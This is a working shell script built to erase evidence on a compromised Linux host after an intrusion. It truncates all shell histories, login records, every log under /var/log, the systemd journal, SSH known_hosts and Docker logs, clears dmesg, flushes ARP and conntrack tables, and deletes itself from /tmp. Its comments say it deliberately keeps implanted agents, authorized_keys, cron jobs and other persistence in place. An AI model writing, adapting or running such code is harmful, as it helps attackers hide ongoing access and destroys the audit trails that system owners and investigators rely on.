#!/bin/sh
# cleanup_traces_ip.sh — wipe operation records and every IP record on a host.
#
# Removes only evidence:
#   * shell / interpreter histories for every home in /etc/passwd (+ --user)
#   * login records (wtmp / btmp / lastlog / faillog / tallylog / utmp)
#   * everything under /var/log (auth.log, syslog, nginx, audit, journal, ...)
#     and /run/log
#   * systemd journal (journalctl --rotate + --vacuum-time=1s, then files)
#   * SSH known_hosts files (they can contain addresses of hosts we reached)
#   * docker container json logs
#   * kernel ring buffer (dmesg -C)
#   * network state caches: ARP/neighbour table and conntrack table
#
# It NEVER kills a process and NEVER removes agent payloads, mirror files,
# SSH authorized_keys, cron entries, systemd units or any other persistence
# artefact.  No IP address is printed by this script itself.
#
# Usage:
#   cleanup_traces_ip.sh [--user NAME] [--dry-run] [--no-net-state] [--no-kmsg]
#
#   --user NAME      extra home directory to clean (all /etc/passwd homes are
#                    cleaned anyway)
#   --no-net-state   skip ip neigh flush / conntrack -F (flushing conntrack can
#                    briefly reset NATed flows, the agent reconnects)
#   --no-kmsg        skip dmesg -C
#   --dry-run        print actions only, change nothing

set -u

DRY_RUN=0
USER_NAME=""
NET_STATE=1
KMSG=1

log()  { printf '[cleanup-traces-ip] %s\n' "$*"; }
fail() { printf '[cleanup-traces-ip] ERROR: %s\n' "$*" >&2; exit 1; }
have() { command -v "$1" >/dev/null 2>&1; }

while [ $# -gt 0 ]; do
    case "$1" in
        --user)          USER_NAME="${2:-}"; shift 2 ;;
        --dry-run)       DRY_RUN=1; shift ;;
        --no-net-state)  NET_STATE=0; shift ;;
        --no-kmsg)       KMSG=0; shift ;;
        --help|-h)       sed -n '2,26p' "$0" 2>/dev/null; exit 0 ;;
        *)               fail "unknown argument: $1" ;;
    esac
done

# Remove the uploaded copy from /tmp as soon as it is parsed.
case "$0" in
    /tmp/*|/var/tmp/*) rm -f -- "$0" 2>/dev/null || true ;;
esac

[ -n "$USER_NAME" ] || USER_NAME="$(id -un 2>/dev/null || echo root)"

# truncate_file PATH — zero the content, keep the inode / permissions.
truncate_file() {
    _tf=$1
    [ -f "$_tf" ] || return 0
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN truncate $_tf"
        return 0
    fi
    if : > "$_tf" 2>/dev/null; then
        log "truncated $_tf"
    else
        log "WARN cannot truncate $_tf"
    fi
}

# --- 1. shell / interpreter histories + known_hosts for every home ---------
clean_home() {
    _h=$1
    [ -d "$_h" ] || return 0
    for _f in \
        "$_h/.bash_history" "$_h/.zsh_history" "$_h/.sh_history" \
        "$_h/.ash_history" "$_h/.dash_history" "$_h/.ksh_history" \
        "$_h/.mksh_history" "$_h/.bash_eternal_history" \
        "$_h/.python_history" "$_h/.node_repl_history" \
        "$_h/.psql_history" "$_h/.mysql_history" "$_h/.rediscli_history" \
        "$_h/.sqlite_history" "$_h/.gdb_history" "$_h/.irb_history" \
        "$_h/.lesshst" "$_h/.viminfo" "$_h/.wget-hsts" \
        "$_h/.local/share/fish/fish_history" \
        "$_h/.ssh/known_hosts" "$_h/.ssh/known_hosts2" "$_h/.ssh/known_hosts.old"
    do
        truncate_file "$_f"
    done
    for _d in "$_h/.zsh_sessions"; do
        [ -d "$_d" ] || continue
        for _f in "$_d"/*; do
            [ -f "$_f" ] && truncate_file "$_f"
        done
    done
}

clean_all_homes() {
    _seen=""
    for _home in $(awk -F: 'length($6) > 0 { print $6 }' /etc/passwd 2>/dev/null | sort -u); do
        case " $_seen " in *" $_home "*) continue ;; esac
        _seen="$_seen $_home"
        clean_home "$_home"
    done
    _uh=""
    if [ "$USER_NAME" = "root" ]; then
        _uh=${HOME:-/root}
    else
        _uh=$(getent passwd "$USER_NAME" 2>/dev/null | cut -d: -f6)
        [ -n "$_uh" ] || _uh="/home/$USER_NAME"
    fi
    case " $_seen " in
        *" $_uh "*) ;;
        *) clean_home "$_uh" ;;
    esac
    for _home in /home/*; do
        [ -d "$_home" ] || continue
        case " $_seen " in
            *" $_home "*) ;;
            *) clean_home "$_home" ;;
        esac
    done
}

log "cleaning histories and known_hosts (all homes, --user $USER_NAME)"
clean_all_homes

# --- 2. login records ------------------------------------------------------
for _f in /var/log/wtmp /var/log/btmp /var/log/lastlog /var/log/faillog \
          /var/log/tallylog /var/log/utmp /run/utmp /var/run/utmp \
          /var/adm/wtmp /var/adm/lastlog; do
    truncate_file "$_f"
done
for _f in /etc/ssh/ssh_known_hosts /etc/ssh/ssh_known_hosts2; do
    truncate_file "$_f"
done

# --- 3. systemd journal ----------------------------------------------------
if [ "$DRY_RUN" -eq 1 ]; then
    log "DRY-RUN journalctl --rotate + --vacuum-time=1s"
elif have journalctl; then
    journalctl --rotate >/dev/null 2>&1 || true
    journalctl --vacuum-time=1s >/dev/null 2>&1 || true
    log "journal rotated and vacuumed"
fi

# --- 4. every log file under /var/log, /run/log, container logs ------------
wipe_tree() {
    _root=$1
    [ -d "$_root" ] || return 0
    _count=$(find "$_root" -xdev -type f 2>/dev/null | wc -l)
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN wipe $_count file(s) under $_root"
        return 0
    fi
    find "$_root" -xdev -type f -exec sh -c 'for f in "$@"; do : > "$f" 2>/dev/null || true; done' sh {} + 2>/dev/null
    log "wiped $_count file(s) under $_root"
}

wipe_tree /var/log
wipe_tree /run/log
wipe_tree /var/adm
if [ -d /var/lib/docker/containers ]; then
    _count=$(find /var/lib/docker/containers -xdev -type f -name '*-json.log*' 2>/dev/null | wc -l)
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN wipe $_count docker container log(s)"
    else
        find /var/lib/docker/containers -xdev -type f -name '*-json.log*' \
            -exec sh -c 'for f in "$@"; do : > "$f" 2>/dev/null || true; done' sh {} + 2>/dev/null
        log "wiped $_count docker container log(s)"
    fi
fi

# --- 5. kernel ring buffer -------------------------------------------------
if [ "$KMSG" -eq 1 ]; then
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN dmesg -C"
    elif have dmesg; then
        dmesg -C >/dev/null 2>&1 || dmesg -c >/dev/null 2>&1 || true
        log "kernel ring buffer cleared"
    fi
fi

# --- 6. network state caches (ARP / conntrack) -----------------------------
if [ "$NET_STATE" -eq 1 ]; then
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN ip neigh flush all; conntrack -F"
    else
        if have ip; then
            ip neigh flush all 2>/dev/null || ip -4 neigh flush all 2>/dev/null || true
            log "neighbour (ARP) table flushed"
        fi
        if have conntrack; then
            conntrack -F 2>/dev/null || true
            log "conntrack table flushed"
        fi
    fi
fi

log "trace wipe finished (no process, agent, mirror or persistence file was touched)"
exit 0
